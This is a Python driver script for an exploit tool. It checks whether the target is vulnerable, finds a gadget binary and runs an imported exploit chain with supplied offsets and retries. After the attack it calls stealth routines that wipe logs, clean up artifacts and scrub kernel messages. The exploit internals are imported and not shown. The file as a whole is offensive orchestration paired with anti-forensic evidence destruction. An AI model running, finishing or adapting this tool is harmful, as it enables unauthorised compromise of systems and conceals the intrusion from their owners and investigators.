from source.core import banner, cli, logger, safecheck, gadget
from source.core import exploit as chain
from source.stealth import log_wipe, artifact_cleanup, dmesg_scrub

def run(args, log):
    report = safecheck.check()
    if not report.vulnerable:
        return {"ok": False}
    binary = gadget.find_binary(args.gadget_bin)
    if not binary:
        return {"ok": False, "error": "gadget missing"}
    outcome = chain.run(binary, args.udc, args.offsets, 0x1000000, retries=args.retry, delay=2.0)
    log_wipe.run()
    artifact_cleanup.run()
    dmesg_scrub.run()
    return outcome

def main():
    args = cli.parse_args()
    log = logger.get_logger(False, True)
    banner.banner()
    return run(args, log)

if __name__ == "__main__":
    main()
